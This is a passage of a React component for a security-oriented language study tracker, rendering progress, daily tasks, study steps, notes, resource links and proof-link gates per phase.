                <div className="h-full bg-[#4ade80] rounded-full transition-all duration-500" style={{ width: `${overall.pct}%` }} />
              </div>
            </div>
            <div className="flex items-center gap-1.5 text-xs text-[#e0b84a] shrink-0">
              <Flame size={14} />
              <span>{streak} day streak</span>
            </div>
          </div>
        </div>

        {nextTask ? (
          <button
            onClick={jumpToNextTask}
            className="w-full text-left mb-6 p-4 rounded-lg border border-[#2a4a32] bg-[#0f1a12] hover:bg-[#111f15] transition-colors"
          >
            <div className="flex items-center gap-2 text-xs tracking-widest text-[#4ade80] mb-2">
              <Gauge size={12} />
              <span>TODAY'S TASK</span>
              <span className="text-[#5a6b5a]">· {stepLabel(nextTask.phase)}</span>
            </div>
            <div className="text-sm text-[#e8f0e8] leading-snug">{nextTask.topic.t}</div>
            <div className="text-xs text-[#8a9b8a] mt-1.5">{nextTask.topic.dep}</div>
          </button>
        ) : (
          <div className="mb-6 p-4 rounded-lg border border-[#2a4a32] bg-[#0f1a12] text-sm text-[#4ade80]">All steps complete. Now build something real with it.</div>
        )}

        <div className="mb-6 p-4 rounded-lg border border-[#1e2b22] bg-[#0d1310]">
          <div className="text-xs tracking-widest text-[#4ade80] mb-1">HOW MUCH TO LEARN</div>
          <p className="text-xs text-[#5a6b5a] mb-3 leading-relaxed">
            Each language has a target level and a stop line. Reach the level, do the proof projects, then stop and use the language. Going past the stop line is the usual way to waste months.
          </p>
          <div className="space-y-2 mb-4">
            {LEVELS.map((l) => (
              <div key={l.name} className="text-xs leading-relaxed">
                <span className="text-[#e0b84a]">{l.name}: </span>
                <span className="text-[#8a9b8a]">{l.text}</span>
              </div>
            ))}
          </div>
          <div className="space-y-3">
            {ORDER.map(phaseById).map((p) => {
              const prog = phaseProgress(p);
              return (
                <div key={p.id} className="pl-3 border-l-2 border-[#2a4a32]">
                  <div className="flex items-center justify-between gap-2 flex-wrap">
                    <span className="text-sm text-[#e8f0e8] font-semibold">{p.title}</span>
                    <span className="text-xs text-[#e0b84a]">{p.level} · {prog.done}/{prog.total} topics</span>
                  </div>
                  <div className="text-xs text-[#8a9b8a] mt-1 leading-relaxed">{p.canDo}</div>
                  <div className="text-xs text-[#5a6b5a] mt-1 leading-relaxed"><span className="text-[#e0824a]">Stop line: </span>{p.stop.join(" · ")}</div>
                </div>
              );
            })}
          </div>
        </div>

        <div className="mb-6 p-4 rounded-lg border border-[#1e2b22] bg-[#0d1310]">
          <div className="text-xs tracking-widest text-[#4ade80] mb-2">HOW TO STUDY ANY TOPIC</div>
          <ol className="space-y-1.5 text-xs text-[#8a9b8a] leading-relaxed list-decimal pl-4">
            <li><span className="text-[#e0b84a]">Watch</span> the linked video or lecture first. Skip it only when the topic says no video was found.</li>
            <li><span className="text-[#e0b84a]">Read</span> the main link for exact names and arguments, then skim the extra reading.</li>
            <li><span className="text-[#e0b84a]">Type it yourself.</span> Do not paste examples. Break them and fix them.</li>
            <li><span className="text-[#e0b84a]">Check the finish line.</span> Do the "Done when" task with no notes open.</li>
            <li><span className="text-[#e0b84a]">Write one note</span> about what surprised you, then tick the topic.</li>
          </ol>
          <p className="text-xs text-[#5a6b5a] mt-3 leading-relaxed">
            Many video links open a Class Central page that lists the original YouTube videos in order. Use its Direct link button to watch them. University and course sites are linked directly.
          </p>
        </div>

        <div className="mb-6 p-4 rounded-lg border border-[#1e2b22] bg-[#0d1310]">
          <div className="text-xs tracking-widest text-[#4ade80] mb-2">DAILY LOG</div>
          <div className="flex gap-2">
            <input
              value={logDraft}
              onChange={(e) => setLogDraft(e.target.value)}
              onKeyDown={(e) => { if (e.key === "Enter") addLogEntry(); }}
              placeholder="What did you build or learn today?"
              className="flex-1 text-sm bg-[#0a120c] border border-[#1e2b22] rounded px-3 py-2 text-[#d8e4d8] placeholder-[#5a6b5a] focus:outline-none focus:border-[#2a4a32]"
            />
            <button onClick={addLogEntry} className="text-xs px-3 rounded border border-[#2a4a32] text-[#4ade80] hover:bg-[#111a13]">Add</button>
          </div>
          {logEntries.length > 0 && (
            <div className="mt-3 space-y-1.5 max-h-48 overflow-y-auto">
              {logEntries.slice(0, 20).map((e) => (
                <div key={e.id} className="flex items-start justify-between gap-3 text-xs">
                  <span className="text-[#8a9b8a]"><span className="text-[#5a6b5a]">{e.date} </span>{e.text}</span>
                  <button onClick={() => setLogEntries((prev) => prev.filter((x) => x.id !== e.id))} className="text-[#5a6b5a] hover:text-[#e0824a] shrink-0">remove</button>
                </div>
              ))}
            </div>
          )}
        </div>

        <div className="flex flex-wrap items-center gap-2 mb-3">
          <button onClick={() => setShowAll((v) => !v)} className={`text-xs px-2.5 py-1.5 rounded border hover:border-[#2a4a32] ${showAll ? "border-[#2a4a32] text-[#4ade80]" : "border-[#1e2b22] text-[#8a9b8a]"}`}>
            {showAll ? "Details: all shown" : "Details: tap a topic"}
          </button>
          <button onClick={() => setFocus((f) => !f)} className={`text-xs px-2.5 py-1.5 rounded border hover:border-[#2a4a32] ${focus ? "border-[#2a4a32] text-[#4ade80]" : "border-[#1e2b22] text-[#8a9b8a]"}`}>
            {focus ? "Focus mode: on" : "Focus mode: off"}
          </button>
          <button onClick={() => setExpanded({})} className="text-xs px-2.5 py-1.5 rounded border border-[#1e2b22] text-[#8a9b8a] hover:border-[#2a4a32]">Collapse all</button>
          {msg && <span className="text-xs text-[#e0b84a]">{msg}</span>}
        </div>

        <div className="space-y-3">
          {ORDER.map(phaseById).filter((ph) => !focus || !nextTask || ph.id === nextTask.phase.id).map((phase) => {
            const prog = phaseProgress(phase);
            const isOpen = !!expanded[phase.id];
            const isComplete = prog.pct === 100 && gateOk(gates, phase.id);
            return (
              <div key={phase.id} ref={(el) => (phaseRefs.current[phase.id] = el)} className="rounded-lg border border-[#1e2b22] bg-[#0d1310] overflow-hidden">
                <button
                  onClick={() => setExpanded((prev) => ({ ...prev, [phase.id]: !prev[phase.id] }))}
                  className="w-full flex items-center gap-3 p-4 text-left hover:bg-[#101813] transition-colors"
                >
                  {isOpen ? <ChevronDown size={16} className="text-[#5a6b5a] shrink-0" /> : <ChevronRight size={16} className="text-[#5a6b5a] shrink-0" />}
                  <div className="min-w-0 flex-1">
                    <div className="flex items-center gap-2 flex-wrap">
                      <span className="text-xs text-[#4ade80] shrink-0">{stepLabel(phase)}</span>
                      <span className="text-sm text-[#e8f0e8] font-semibold">{phase.title}</span>
                      <span className="text-xs text-[#e0b84a]">{phase.level}</span>
                    </div>
                    <div className="text-xs text-[#5a6b5a] mt-0.5 hidden sm:block">{phase.tagline}</div>
                  </div>
                  <div className="flex items-center gap-2 shrink-0">
                    <span className={`text-xs ${isComplete ? "text-[#4ade80]" : "text-[#5a6b5a]"}`}>{prog.done}/{prog.total}</span>
                    {gateOk(gates, phase.id) && <span className="text-xs text-[#e0b84a]">gate</span>}
                    {isComplete && <CheckCircle2 size={16} color="#4ade80" />}
                  </div>
                </button>
                <div className="h-0.5 bg-[#151d17]">
                  <div className="h-full bg-[#4ade80] transition-all duration-500" style={{ width: `${prog.pct}%` }} />
                </div>

                {isOpen && (
                  <div className="p-4 border-t border-[#1e2b22]">
                    <div className="space-y-2 mb-4 text-xs leading-relaxed">
                      <div><span className="text-[#e0b84a]">Why this in security: </span><span className="text-[#8a9b8a]">{phase.why}</span></div>
                      <div><span className="text-[#e0b84a]">At the target level you can: </span><span className="text-[#8a9b8a]">{phase.canDo}</span></div>
                      <div><span className="text-[#e0824a]">Stop line, do not learn: </span><span className="text-[#8a9b8a]">{phase.stop.join(" · ")}</span></div>
                    </div>

                    <div className="mb-4 p-3 rounded border border-[#1e2b22] bg-[#0a120c]">
                      <div className="flex items-center gap-1.5 text-xs tracking-widest text-[#4ade80] mb-1.5"><Play size={11} /><span>VIDEO COURSES AND HOW TO USE THEM</span></div>
                      <p className="text-xs text-[#8a9b8a] mb-2 leading-relaxed">{phase.guide}</p>
                      <div className="space-y-1.5">
                        {phase.courses.map((c) => (
                          <div key={c.u} className="text-xs leading-relaxed">
                            <ResourceLink label={c.l} url={c.u} primary />
                            {c.n && <span className="text-[#5a6b5a]">{" — " + c.n}</span>}
                          </div>
                        ))}
                      </div>
                    </div>

                    <div className="space-y-2">
                      {orderedTopics(phase).map(({ topic, idx, subName }) => {
                        const key = `${phase.id}-${idx}`;
                        const done = !!checked[key];
                        const isNext = nextTask && nextTask.phase.id === phase.id && nextTask.idx === idx;
                        const learnOpen = showAll || !!openLearn[key] || isNext;
                        const noteIsOpen = openNote === key;
                        return (
                          <Fragment key={idx}>
                            {subName && (
                              <div className="flex items-center justify-between pt-3 pb-1 mt-2 border-t border-[#1e2b22]">
                                <span className="text-xs text-[#4ade80] tracking-wide">{subName}</span>
                                <span className="text-xs text-[#5a6b5a]">{subProgress(phase, subName, checked)}</span>
                              </div>
                            )}
                            <div className={`rounded border ${isNext ? "border-[#2a4a32] bg-[#0f1a12]" : "border-[#1e2b22] bg-[#0d1310]"}`}>
                              <div className="flex items-start gap-3 p-3">
                                <button onClick={() => toggleItem(phase.id, idx)} aria-label={done ? "Mark as not done" : "Mark as done"} className="mt-0.5 shrink-0">
                                  {done ? <CheckCircle2 size={18} color="#4ade80" /> : <Circle size={18} color="#3a4a3a" />}
                                </button>
                                <div className="min-w-0 flex-1">
                                  <div className="flex items-start justify-between gap-3">
                                    <span className={`text-sm leading-snug ${done ? "text-[#5a6b5a] line-through" : "text-[#e8f0e8]"}`}>{topic.t}</span>
                                    <div className="shrink-0 mt-0.5"><DifficultyMeter level={topic.d} /></div>
                                  </div>
                                  <div className="flex items-start gap-1.5 mt-1.5 text-xs text-[#8a9b8a] leading-relaxed">
                                    <Target size={12} className="shrink-0 mt-0.5 text-[#5a6b5a]" />
                                    <span>{topic.dep}</span>
                                  </div>
                                  <div className="text-xs text-[#5a6b5a] mt-1.5 leading-relaxed"><span className="text-[#e0b84a]">Why: </span>{topic.why}</div>
                                  <div className="mt-2">
                                    <div className="flex items-center gap-1 text-xs text-[#e0b84a] mb-1"><Play size={11} /><span>Watch</span></div>
                                    {topic.video && topic.video.length > 0 ? (
                                      <div className="space-y-1">
                                        {topic.video.map((v) => (
                                          <div key={v.u + v.n} className="text-xs leading-relaxed">
                                            <ResourceLink label={v.l} url={v.u} />
                                            {v.n && <span className="text-[#5a6b5a]">{" — " + v.n}</span>}
                                          </div>
                                        ))}
                                      </div>
                                    ) : (
                                      <div className="text-xs text-[#5a6b5a]">No dedicated free video verified for this topic. Use the reading links below and the practice step.</div>
                                    )}
                                  </div>
                                  <div className="flex flex-wrap items-center gap-x-3 gap-y-1 mt-2">
                                    <button onClick={() => setOpenLearn((prev) => ({ ...prev, [key]: !prev[key] }))} className="text-xs text-[#4ade80] hover:underline underline-offset-2">
                                      {learnOpen ? "Hide what to learn" : "What to learn"}
                                    </button>
                                    <ResourceLink label={topic.r} url={topic.u} primary />
                                    <button onClick={() => setOpenNote(noteIsOpen ? null : key)} className="flex items-center gap-1 text-xs text-[#5a6b5a] hover:text-[#8a9b8a]">
                                      <StickyNote size={11} />
                                      <span>{notes[key] ? "Edit note" : "Note"}</span>
                                    </button>
                                  </div>
                                  {learnOpen && <LearnBlock learn={topic.learn} />}
                                  {topic.more && topic.more.length > 0 && (
                                    <div className="mt-1.5 flex flex-wrap items-center gap-x-3 gap-y-1">
                                      <span className="text-xs text-[#5a6b5a]">More free resources:</span>
                                      {topic.more.map((m) => (
                                        <ResourceLink key={m.u} label={m.l} url={m.u} />
                                      ))}
                                    </div>
                                  )}
                                  {noteIsOpen && (
                                    <textarea
                                      value={notes[key] || ""}
                                      onChange={(e) => setNotes((prev) => ({ ...prev, [key]: e.target.value }))}
                                      placeholder="Your notes, gotchas, commands you keep forgetting..."
                                      rows={3}
                                      className="w-full mt-2 text-xs bg-[#0a120c] border border-[#1e2b22] rounded px-2.5 py-2 text-[#d8e4d8] placeholder-[#5a6b5a] focus:outline-none focus:border-[#2a4a32]"
                                    />
                                  )}
                                </div>
                              </div>
                            </div>
                          </Fragment>
                        );
                      })}
                    </div>

                    <div className="mt-4 pt-3 border-t border-[#1e2b22]">
                      <div className="flex items-center justify-between mb-1">
                        <span className="text-xs tracking-widest text-[#e0b84a]">GATE · PROOF LINK</span>
                        <span className={`text-xs ${gateOk(gates, phase.id) ? "text-[#4ade80]" : "text-[#5a6b5a]"}`}>{gateOk(gates, phase.id) ? "passed" : "not passed"}</span>
                      </div>
                      <p className="text-xs text-[#5a6b5a] mb-2 leading-relaxed">
                        Paste a public link to {phase.gate} This phase only counts as complete with the link.
                      </p>
                      <input
                        value={gates[phase.id] || ""}
                        onChange={(e) => setGates((prev) => ({ ...prev, [phase.id]: e.target.value }))}
                        placeholder="https://github.com/you/your-proof"
                        className="w-full text-xs bg-[#0a120c] border border-[#1e2b22] rounded px-2.5 py-2 text-[#d8e4d8] placeholder-[#5a6b5a] focus:outline-none focus:border-[#2a4a32]"
                      />
                    </div>
                  </div>
                )}
              </div>
            );
          })}
        </div>

        <div className="mt-10 text-xs text-[#5a6b5a] leading-relaxed">
          Progress saves automatically in this browser. Download a backup before clearing your browser data. Practice scanning, exploitation and malware handling only on systems you own or on lab and CTF targets, inside a VM.
        </div>
      </div>
    </div>
  );
}
